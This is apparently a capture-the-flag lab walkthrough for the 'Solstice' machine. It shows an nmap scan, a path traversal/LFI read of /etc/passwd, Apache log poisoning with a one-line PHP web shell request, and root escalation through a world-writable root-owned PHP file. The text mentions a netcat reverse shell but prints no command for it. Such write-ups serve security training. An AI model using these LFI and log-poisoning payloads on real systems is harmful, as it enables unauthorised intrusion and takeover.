# Solstice

## Enumeration&#x20;

### Nmap scan&#x20;

```
PORT      STATE SERVICE     REASON         VERSION
21/tcp    open  ftp         syn-ack ttl 61 pyftpdlib 1.5.6
| ftp-syst: 
|   STAT: 
| FTP server status:
|  Connected to: 192.168.106.72:21
|  Waiting for username.
|  TYPE: ASCII; STRUcture: File; MODE: Stream
|  Data connection closed.
|_End of status.
22/tcp    open  ssh         syn-ack ttl 61 OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey: 
|   2048 67:89:33:8d:57:f9:c5:bb:c4:fe:b3:32:26:a5:72:f9 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC4Y9c2DU/ppcmghVnIsgDN6v8aenfj+z+5p38my6o2BQ7xia6fJXuCJ9b2YjrmxhZMBfsk6dK/azJzgYHO+CwXpacVibyPnIHcIg7h/MKiYYdhQhMb6iGQ86DvQAq3sXQOqIwEZ92VRaIzbDXfRi9dkL1Q7E9u6flK7sJhZiriQPmi1BytNHOgPiVJYggQpk/qVUPpfmghFHK27bTnVQw/FUCM8icFmTmDs3jEpQvcT5M2emf6q10ZbVd/YcPk4LGk1d87YBxD1tsFem0WdgGeV6YLPvH1EodP8gFPGbRmSJ0N2R4yb3GVfsiCF+mmWOw1/Acwv39D9RMwIU0Zd5rx
|   256 2b:44:a0:05:6d:ed:ab:39:df:a0:ba:95:ae:8c:c4:32 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBD+f4pws0uhcpSto63zGhqdq3/WvZknc4FEn82US3wsw8Xc9QH1Kb/357sOy+9WggKzFLptY0XkI3se33+8XWug=
|   256 68:d1:f1:65:82:b7:84:f5:c7:a7:72:60:0e:74:95:46 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDXGib10PaiaDfQJMj2X03vwpa2mdTfdOxniyWZwm30K
25/tcp    open  smtp        syn-ack ttl 61 Exim smtpd
| smtp-commands: lab-pg-10-debian10-solstice-241-056 Hello nmap.scanme.org [192.168.45.182], SIZE 52428800, 8BITMIME, PIPELINING, CHUNKING, PRDR, HELP
|_ Commands supported: AUTH HELO EHLO MAIL RCPT DATA BDAT NOOP QUIT RSET HELP
80/tcp    open  http        syn-ack ttl 61 Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
139/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp   open  netbios-ssn syn-ack ttl 61 Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
2121/tcp  open  ftp         syn-ack ttl 61 pyftpdlib 1.5.6
| ftp-syst: 
|   STAT: 
| FTP server status:
|  Connected to: 192.168.106.72:2121
|  Waiting for username.
|  TYPE: ASCII; STRUcture: File; MODE: Stream
|  Data connection closed.
|_End of status.
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drws------   2 www-data www-data     4096 Jun 18  2020 pub
3128/tcp  open  http-proxy  syn-ack ttl 61 Squid http proxy 4.6
|_http-server-header: squid/4.6
|_http-title: ERROR: The requested URL could not be retrieved
8593/tcp  open  http        syn-ack ttl 61 PHP cli server 5.5 or later (PHP 7.3.14-1)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
54787/tcp open  http        syn-ack ttl 61 PHP cli server 5.5 or later (PHP 7.3.14-1)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
62524/tcp open  ftp         syn-ack ttl 61 FreeFloat ftpd 1.00
```

### Port 80, 8593 - HTTP

<figure><img src="../.gitbook/assets/image (699).png" alt=""><figcaption></figcaption></figure>



The website loads book pages using a `book` parameter in the URL, like `?book=somebook.php`. It doesn't check what you put in there, so I tried walking up out of the folder it expects files in using `../../../../etc/passwd`. It worked and the page printed the contents of `/etc/passwd` right back at me.

```
http://192.168.106.72:8593/index.php?book=../../../../etc/passwd
```



<figure><img src="../.gitbook/assets/image (700).png" alt=""><figcaption></figcaption></figure>

Tried looking for sensitive data but could not find anything, so moving with log poisoning. Port 80 is running on apache&#x20;

<figure><img src="../.gitbook/assets/image (701).png" alt=""><figcaption></figcaption></figure>

injected a small php code with nc on port 80&#x20;

```
GET /<?php system($_GET['cmd']); ?> HTTP/1.1
```

<figure><img src="../.gitbook/assets/image (702).png" alt=""><figcaption></figcaption></figure>

Now when I visit the page, I am able to see the error 400 request in access.log

```
/var/log/apache2/access.log
```

<figure><img src="../.gitbook/assets/image (703).png" alt=""><figcaption></figcaption></figure>

Since the PHP shell code was already sitting in the log, I appended `&cmd=id` to trigger execution via the LFI  confirmed code execution as `www-data`.

<figure><img src="../.gitbook/assets/image (705).png" alt=""><figcaption></figcaption></figure>

From there, used `&cmd=` with a netcat reverse shell payload to pop a full interactive terminal

<figure><img src="../.gitbook/assets/image (704).png" alt=""><figcaption></figcaption></figure>



### Privilege Escalation

While exploring `/var/tmp`, found a folder `sv/` containing an `index.php` file owned by `root:root` but writable by everyone (`rwxrwxrwx`). Checked its contents  it just said "under construction.

<figure><img src="../.gitbook/assets/image (706).png" alt=""><figcaption></figcaption></figure>

Found an open port listening on port 57 , when tried connecting, I got a under construction banner message. This helped me to identify how to trigger the it to escalate privileges to root

<figure><img src="../.gitbook/assets/image (707).png" alt=""><figcaption></figcaption></figure>

Modified php file and caught the callback on my listener as **root**



<figure><img src="../.gitbook/assets/image (709).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (710).png" alt=""><figcaption></figcaption></figure>
